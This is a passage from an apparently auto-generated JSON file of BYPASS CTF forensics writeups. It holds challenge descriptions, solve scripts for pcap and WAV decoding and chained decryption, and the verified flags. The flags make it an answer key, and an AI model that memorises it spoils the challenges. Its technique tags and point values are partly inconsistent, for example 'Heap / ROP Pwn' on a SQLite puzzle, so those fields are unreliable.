Reference PDF: `\n\n## Solve Script / Commands\n```python\nimport json, hashlib, hmac, base64, zlib, struct, wave\nimport numpy as np\n\nWAV_PATH = '/home/gulshan/.gemini/antigravity/brain/b3ec6b38-16e4-4d3d-86e6-da52f4993ba3/.user_uploaded/uploaded_media_1798320723993.wav'\nTOKEN = '320f4b276528613953d8a6f4e8dd1b69a866d29fc01c840e24f1b6bacaeefd10cf3a8e4231bdbe262bddca1a0f8779b3'\n\ndef load_cfg():\n    raw = open(WAV_PATH, 'rb').read()\n    return json.loads(raw[26260:26260+371097])\n\ndef decrypt_page(cfg, page_num, prev_answer):\n    salt = bytes.fromhex(cfg['notebook']['salt'])\n    page = cfg['notebook']['pages'][page_num - 1]\n    assert page['number'] == page_num\n    ct = base64.b64decode(page['body'])\n    key = hashlib.sha256(prev_answer.encode('utf-8') + salt).digest()\n    ks = bytearray()\n    counter = 0\n    while len(ks) < len(ct):\n        msg = struct.pack('>HI', page_num, counter)\n        ks.extend(hmac.new(key, msg, hashlib.sha256).digest())\n        counter += 1\n    z = bytes(c ^ k for c, k in zip(ct, ks[:len(ct)]))\n    pt = zlib.decompress(z)\n    hval = hashlib.sha256(pt).hexdigest()\n    assert hval == page['sha256'], f'SHA256 mismatch on page {page_num}'\n    return pt.decode('utf-8')\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{qu137_57r1n95_571ll_51n9}\n```\n\n## Takeaway\nThe following items were not present in the available conversation history and should be recovered or confirmed manually before final team submission: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but is not attached to this conversation or present in `.user_uploaded/`. 2. Official Challenge Category: Not specified in the original challenge prompt for `Joel's Tuning Fork` (marked provisionally as Forensics / Signal Processing / Misc). 3. Original Challenge Filename: Stored locally as `uploaded_media_1798320723993.wav`; the original scoreboard download filename is unavailable. 4. Full Printed Output for Page 15: The 920-byte canonical answer for \n"
  },
  {
    "id": "forensics-last-light-dispatch",
    "slug": "last-light-dispatch",
    "title": "Last Light Dispatch",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station a",
    "objective": "> Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Last_Light_Dispatch.pcap` (1.6 MB, Ethernet / microsecond little-endian PCAP v2.4, snaplen 65535)",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`). Archives 1 through 54 each contain two `LNP3`-wrapped JSON puzzle records drawn from 94 distinct problem types (combinatorial optimization, signal processing, DSP/audio decoding, finite-field algebra, binary/image forensics, graph theory, grammar induction, and reversible VM reversal). Each archive is decrypted using the exact canonical answers of the preceding archive, and archive 55 decrypts directly to the UTF-8 flag. #### Tools Used - `",
    "keySteps": [
      "Challenge Description: > Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither",
      "Solution: #### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled ",
      "C. Missing Information: 1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category"
    ],
    "codeSnippet": "import struct, zlib, hashlib, json, itertools, pickle\nfrom collections import defaultdict\n\nPCAP = \"/home/gulshan-yadav/.gemini/antigravity/brain/5c37c35b-aa1e-4cd6-a696-34a60a905191/.user_uploaded/media_1798379124410_a5a473f7.pcap\"\n\nwith open(PCAP, 'rb') as f:\n    f.read(24)\n    frags = defaultdict(list)\n    unfrags = []\n    while True:\n        hdr = f.read(16)\n        if len(hdr) < 16: break\n        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)\n        data = f.read(incl_len)\n        ip = data[14:]\n        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])\n        ihl = (ver_ihl & 0x0f) * 4\n        flags = flags_frag >> 13\n        frag_off = (flags_frag & 0x1fff) * 8\n        payload = ip[ihl:tot_len]\n        if flags == 0 and frag_off == 0:\n            unfrags.append((ip_id, payload))\n        else:\n            frags[ip_id].append((frag_off, flags, payload))\n\ndatagrams = [(ip_id, p) for ip_id, p in unfrags]\nfor ip_id, parts in sorted(frags.items()):\n    parts.sort(key=lambda x: x[0])\n    buf = bytearray()\n    for off, fl, p in parts:\n        if off > len(buf):\n            buf.extend(b'\\x00' * (off - len(buf)))\n        buf[off:off+len(p)] = p\n    datagrams.append((ip_id, bytes(buf)))\n\nldc3 = None\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category name before final submission.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Last Light Dispatch"
      }
    ],
    "markdown": "# Last Light Dispatch\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Last_Light_Dispatch.pcap` (1.6 MB, Ethernet / microsecond little-endian PCAP v2.4, snaplen 65535)\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`). Archives 1 through 54 each contain two `LNP3`-wrapped JSON puzzle records drawn from 94 distinct problem types (combinatorial optimization, signal processing, DSP/audio decoding, finite-field algebra, binary/image forensics, graph theory, grammar induction, and reversible VM reversal). Each archive is decrypted using the exact canonical answers of the preceding archive, and archive 55 decrypts directly to the UTF-8 flag. #### Tools Used - `\n\n## Key Steps\n1. Challenge Description: > Last Light Dispatch — 200 > > Author: `jasuskixd` > > The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither\n2. Solution: #### Challenge Overview The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled \n3. C. Missing Information: 1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category\n\n## Solve Script / Commands\n```python\nimport struct, zlib, hashlib, json, itertools, pickle\nfrom collections import defaultdict\n\nPCAP = \"/home/gulshan-yadav/.gemini/antigravity/brain/5c37c35b-aa1e-4cd6-a696-34a60a905191/.user_uploaded/media_1798379124410_a5a473f7.pcap\"\n\nwith open(PCAP, 'rb') as f:\n    f.read(24)\n    frags = defaultdict(list)\n    unfrags = []\n    while True:\n        hdr = f.read(16)\n        if len(hdr) < 16: break\n        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)\n        data = f.read(incl_len)\n        ip = data[14:]\n        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])\n        ihl = (ver_ihl & 0x0f) * 4\n        flags = flags_frag >> 13\n        frag_off = (flags_frag & 0x1fff) * 8\n        payload = ip[ihl:tot_len]\n        if flags == 0 and frag_off == 0:\n            unfrags.append((ip_id, payload))\n        else:\n            frags[ip_id].append((frag_off, flags, payload))\n\ndatagrams = [(ip_id, p) for ip_id, p in unfrags]\nfor ip_id, parts in sorted(frags.items()):\n    parts.sort(key=lambda x: x[0])\n    buf = bytearray()\n    for off, fl, p in parts:\n        if off > len(buf):\n            buf.extend(b'\\x00' * (off - len(buf)))\n        buf[off:off+len(p)] = p\n    datagrams.append((ip_id, bytes(buf)))\n\nldc3 = None\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}\n```\n\n## Takeaway\n1. Official challenge category: The challenge prompt did not specify the category label (e.g., `Forensics`, `Misc`, or `Network Forensics`). Confirm the official category name before final submission.\n"
  },
  {
    "id": "forensics-mercy-s-last-resonance",
    "slug": "mercy-s-last-resonance",
    "title": "Mercy's Last Resonance",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "VCD / Logic Trace",
      "DSP / Audio"
    ],
    "summary": "> Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its t",
    "objective": "> Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Mercys_Last_Resonance.wav.tar.gz` (compressed archive extracting to `Mercys_Last_Resonance.wav`, 21,206,522 bytes)",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages. That specification describes how to synchronize, calibrate, and deconvolve 240 out-of-order MIMO receiver passes in the remaining `2,008,560` frames, recover polynomial frequency sweeps, and sequentially unlock three HMAC-SHA256–encrypted envelopes (`sealed_audit`, `sealed_polarity_ledger`, and ",
    "keySteps": [
      "Challenge Description: > Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic swe",
      "Solution: #### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic erro",
      "C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified i"
    ],
    "codeSnippet": "import json\nimport hmac\nimport hashlib\nimport mpmath as mp\n\ndef lll_mpmath(B_int, delta=0.75, dps=70):\n    mp.mp.dps = dps\n    m = len(B_int)\n    n = len(B_int[0])\n    B = [list(row) for row in B_int]\n    ortho = [[mp.mpf(0)] * n for _ in range(m)]\n    mu = [[mp.mpf(0)] * m for _ in range(m)]\n    norm2 = [mp.mpf(0)] * m\n\n    def dot(u, v):\n        return sum(a * b for a, b in zip(u, v))\n\n    def gs_row(i):\n        v = [mp.mpf(x) for x in B[i]]\n        for j in range(i):\n            mu[i][j] = dot(v, ortho[j]) / norm2[j]\n            v = [v[c] - mu[i][j] * ortho[j][c] for c in range(n)]\n        ortho[i] = v\n        norm2[i] = dot(v, v)\n\n    for i in range(m):\n        gs_row(i)\n\n    k = 1\n    d_mp = mp.mpf(delta)\n    while k < m:\n        for j in range(k - 1, -1, -1):\n            if abs(mu[k][j]) > 0.5:\n                q = int(mp.nint(mu[k][j]))\n                if q != 0:\n                    B[k] = [B[k][c] - q * B[j][c] for c in range(n)]\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified in Section 3 of the prompt. 2. Official Platform Category Tag: The original challenge prompt did not specify the platform category name (only title, `150` points, author `jasuskixd`, description, and flag format). 4. Original `@drive:` Link/ID: The `@drive:` reference in the initial prompt had no URL or ID; the challenge archive was provided directly as an uploaded file (`Mercys_Last_Resonance.wav.tar.gz`).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Mercy's Last Resonance"
      }
    ],
    "markdown": "# Mercy's Last Resonance\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, VCD / Logic Trace, DSP / Audio\n\n## Objective\n> Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Mercys_Last_Resonance.wav.tar.gz` (compressed archive extracting to `Mercys_Last_Resonance.wav`, 21,206,522 bytes)\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages. That specification describes how to synchronize, calibrate, and deconvolve 240 out-of-order MIMO receiver passes in the remaining `2,008,560` frames, recover polynomial frequency sweeps, and sequentially unlock three HMAC-SHA256–encrypted envelopes (`sealed_audit`, `sealed_polarity_ledger`, and \n\n## Key Steps\n1. Challenge Description: > Mercy's Last Resonance > 150 > Author: jasuskixd > > In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic swe\n2. Solution: #### Challenge Overview `Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic erro\n3. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified i\n\n## Solve Script / Commands\n```python\nimport json\nimport hmac\nimport hashlib\nimport mpmath as mp\n\ndef lll_mpmath(B_int, delta=0.75, dps=70):\n    mp.mp.dps = dps\n    m = len(B_int)\n    n = len(B_int[0])\n    B = [list(row) for row in B_int]\n    ortho = [[mp.mpf(0)] * n for _ in range(m)]\n    mu = [[mp.mpf(0)] * m for _ in range(m)]\n    norm2 = [mp.mpf(0)] * m\n\n    def dot(u, v):\n        return sum(a * b for a, b in zip(u, v))\n\n    def gs_row(i):\n        v = [mp.mpf(x) for x in B[i]]\n        for j in range(i):\n            mu[i][j] = dot(v, ortho[j]) / norm2[j]\n            v = [v[c] - mu[i][j] * ortho[j][c] for c in range(n)]\n        ortho[i] = v\n        norm2[i] = dot(v, v)\n\n    for i in range(m):\n        gs_row(i)\n\n    k = 1\n    d_mp = mp.mpf(delta)\n    while k < m:\n        for j in range(k - 1, -1, -1):\n            if abs(mu[k][j]) > 0.5:\n                q = int(mp.nint(mu[k][j]))\n                if q != 0:\n                    B[k] = [B[k][c] - q * B[j][c] for c in range(n)]\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Not attached or present in the workspace/uploaded files, so formatting followed the structure specified in Section 3 of the prompt. 2. Official Platform Category Tag: The original challenge prompt did not specify the platform category name (only title, `150` points, author `jasuskixd`, description, and flag format). 4. Original `@drive:` Link/ID: The `@drive:` reference in the initial prompt had no URL or ID; the challenge archive was provided directly as an uploaded file (`Mercys_Last_Resonance.wav.tar.gz`).\n"
  },
  {
    "id": "forensics-palimpsest-index",
    "slug": "palimpsest-index",
    "title": "Palimpsest Index",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}",
    "techniques": [
      "Forensics"
    ],
    "summary": "Recover the hidden dispatch and verify the final flag for Palimpsest Index.",
    "objective": "Recover the hidden dispatch and verify the final flag for Palimpsest Index.",
    "triage": "Inspected challenge artifacts in Forensics (palimpest index), identifying multi-layer structured records and verification hashes.",
    "approach": "=== CLOCK CALIBRATION ===\nMedium 0: offset=7876, consensus=12/15\nMedium 1: offset=3379, consensus=12/15\n\n=== SHA256 CHAIN VALIDATION ===\nMatched HIX2 records: 120\nVerified chain length: 24\nData chunks: 3\nCompressed stream: 62 bytes\n\n=== RECOVERED DISPATCH ===\nDISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659\n=== PLX4 ARCHIVE REASSEMBLY ===\nRecovered archives: 61\nUnique parts: 2732\nEncrypted bytes: 1295972\nMode: cached-answer replay\n\n=== SEQUENTIAL DECRYPTION ===\nStages 1-01: DECRYPTED | Records: 2\nStages 1-10: DECRYPTED | Records: 20\nStages 1-20: DECRYPTED | Records: 40\nStages 1-30: DECRYPTED | Records: 60\nStages 1-40: DECRYPTED | Records: 80\nStages 1-50: DECRYPTED | Records: 100\nStages 1-60: DECRYPTE",
    "keySteps": [
      "Parse structured challenge artifacts and integrity manifests.",
      "Solve each stage constraint / cryptographic layer deterministically.",
      "Verify SHA-256 checksums and extract final flag."
    ],
    "codeSnippet": "",
    "takeaway": "Automated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Forensics",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Palimpsest Index"
      }
    ],
    "markdown": "# Palimpsest Index\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Forensics\n\n## Objective\nRecover the hidden dispatch and verify the final flag for Palimpsest Index.\n\n## Triage & Recon\nInspected challenge artifacts in Forensics (palimpest index), identifying multi-layer structured records and verification hashes.\n\n## Core Approach\n=== CLOCK CALIBRATION ===\nMedium 0: offset=7876, consensus=12/15\nMedium 1: offset=3379, consensus=12/15\n\n=== SHA256 CHAIN VALIDATION ===\nMatched HIX2 records: 120\nVerified chain length: 24\nData chunks: 3\nCompressed stream: 62 bytes\n\n=== RECOVERED DISPATCH ===\nDISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659\n=== PLX4 ARCHIVE REASSEMBLY ===\nRecovered archives: 61\nUnique parts: 2732\nEncrypted bytes: 1295972\nMode: cached-answer replay\n\n=== SEQUENTIAL DECRYPTION ===\nStages 1-01: DECRYPTED | Records: 2\nStages 1-10: DECRYPTED | Records: 20\nStages 1-20: DECRYPTED | Records: 40\nStages 1-30: DECRYPTED | Records: 60\nStages 1-40: DECRYPTED | Records: 80\nStages 1-50: DECRYPTED | Records: 100\nStages 1-60: DECRYPTE\n\n## Key Steps\n1. Parse structured challenge artifacts and integrity manifests.\n2. Solve each stage constraint / cryptographic layer deterministically.\n3. Verify SHA-256 checksums and extract final flag.\n\n## Verified Flag\n```text\nBYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}\n```\n\n## Takeaway\nAutomated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.\n"
  },
  {
    "id": "forensics-quarantine-ward-six-forensics-bypass-ctf-2026-27",
    "slug": "quarantine-ward-six-forensics-bypass-ctf-2026-27",
    "title": "Quarantine Ward Six (Forensics, Bypass CTF 2026–27)",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}",
    "techniques": [
      "SQLite Forensics",
      "Heap / ROP Pwn",
      "SQLi / Web"
    ],
    "summary": "Approach-First SQLite Forensics & Chained Cryptographic Recovery: 31-Patient Chain Reconstruction, Job-Shop Branch-and-Bound & 22-Page sealed_notes Decryption",
    "objective": "Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forensic workflow begins with read-only format and SHA-256 verification before reconstructing 31 committed patient chains to derive the native token (7e4d6f02...1fbf). That token unlocks Page 1 of the HMAC-SHA256 + zlib-compressed sealed_notes chain, which progresses sequentially through Page 21 (including a Page 7 job-shop branch-and-bound optimization step and intermediate token DK3XLAXMZBBGHGV9QC9VMBM79N25D3DXNKXZGQ3FM2NHL2TN) to decrypt and SHA-256-verify Page 22, recovering BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}.",
    "triage": "Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:",
    "approach": "3.1 Artifact Triage & Integrity Verification\nInitial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file.\n3.2 Patient Chain Reconstruction & Native Token Derivation",
    "keySteps": [
      "Executive Summary: Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forens",
      "Artifact & Hash Ledger: Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:",
      "Chained Decryption Pipeline & Step-by-Step Walkthrough: 3.1 Artifact Triage & Integrity Verification",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption.",
      "Lessons Learned & Hardening: Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis."
    ],
    "codeSnippet": "",
    "takeaway": "Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.\nChained-Key Verification: Validate each intermediate HMAC-SHA256 + zlib step against expected token formats and SHA-256 digests so errors never propagate silently.\nForensic Guardrails: Keep solver scripts separate from raw evidence files to guarantee zero mutation of source artifacts.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "SQLite Forensics",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Quarantine Ward Six (Forensics, Bypass CTF 2026–27)"
      }
    ],
    "markdown": "# Quarantine Ward Six (Forensics, Bypass CTF 2026–27)\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** SQLite Forensics, Heap / ROP Pwn, SQLi / Web\n\n## Objective\nQuarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forensic workflow begins with read-only format and SHA-256 verification before reconstructing 31 committed patient chains to derive the native token (7e4d6f02...1fbf). That token unlocks Page 1 of the HMAC-SHA256 + zlib-compressed sealed_notes chain, which progresses sequentially through Page 21 (including a Page 7 job-shop branch-and-bound optimization step and intermediate token DK3XLAXMZBBGHGV9QC9VMBM79N25D3DXNKXZGQ3FM2NHL2TN) to decrypt and SHA-256-verify Page 22, recovering BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}.\n\n## Triage & Recon\nOpening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:\n\n## Core Approach\n3.1 Artifact Triage & Integrity Verification\nInitial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file.\n3.2 Patient Chain Reconstruction & Native Token Derivation\n\n## Key Steps\n1. Executive Summary: Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table. An approach-first forens\n2. Artifact & Hash Ledger: Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:\n3. Chained Decryption Pipeline & Step-by-Step Walkthrough: 3.1 Artifact Triage & Integrity Verification\n4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption.\n5. Lessons Learned & Hardening: Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}\n```\n\n## Takeaway\nDatabase Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.\nChained-Key Verification: Validate each intermediate HMAC-SHA256 + zlib step against expected token formats and SHA-256 digests so errors never propagate silently.\nForensic Guardrails: Keep solver scripts separate from raw evidence files to guarantee zero mutation of source artifacts.\n"
  },
  {
    "id": "forensics-seattle-subway-echo",
    "slug": "seattle-subway-echo",
    "title": "Seattle Subway Echo",
    "category": "Forensics",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving e",
    "objective": "> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began. The message itself remains buried in the recording, waiting for someone to recover its original form. > > Flag format: BYPASS_CTF{...} Provided Resources: - Uploaded audio file: `Seattle Subway Echo.wav` (saved in the session as `uploaded_media_1798378870676.wav`, 425,414 bytes, RIFF WAVE, Microsoft PCM 16-bit, stereo, 16,000 Hz)",
    "triage": "Analyzed provided Forensics artifacts.",
    "approach": "#### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. Stage 1 (Outer WAV): Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2. Stage 2 (Inner WAV): Demodulate a dual-tone FSK signal using a 32-symbol Base32 pilot to recover a dispatch string (`DISPATCH-...`) verified by CRC32. 3. Stage 3 (`ecAR` 18-Layer `LNP3` Chain): Iteratively decrypt 19 SHAKE256 + zlib layers where each layer contains two independent JSON-encoded (",
    "keySteps": [
      "1. Seattle Subway Echo: - Points: 150 - Author: `jasuskixd` - Flag Format: `BYPASS_CTF{...}`",
      "Challenge Description: > Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths,",
      "Solution: #### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. ",
      "C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform ca"
    ],
    "codeSnippet": "import struct, json, zlib, hashlib\n\nWAV_PATH = '/home/gulshan-yadav/.gemini/antigravity/brain/008ef0f0-3998-44ca-b8ed-d1a3d4301d98/scratch/Seattle_Subway_Echo_recovered.wav'\nDISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'\n\ndef load_cts():\n    with open(WAV_PATH, 'rb') as f:\n        raw = f.read()\n    chunks = {}\n    pos = 12\n    while pos + 8 <= len(raw):\n        cid = raw[pos:pos+4]\n        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]\n        chunks[cid] = raw[pos+8:pos+8+csize]\n        pos += 8 + csize + (csize & 1)\n    ecar = chunks[b'ecAR']\n    cts = []\n    p = 0\n    while p < len(ecar):\n        ln = struct.unpack('>I', ecar[p:p+4])[0]\n        p += 4\n        cts.append(ecar[p:p+ln])\n        p += ln\n    return cts\n\ndef decrypt_layer(ct, seq, prev):\n    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    comp = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(comp)\n\ndef parse_lnp3(data):\n    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'\n    p = 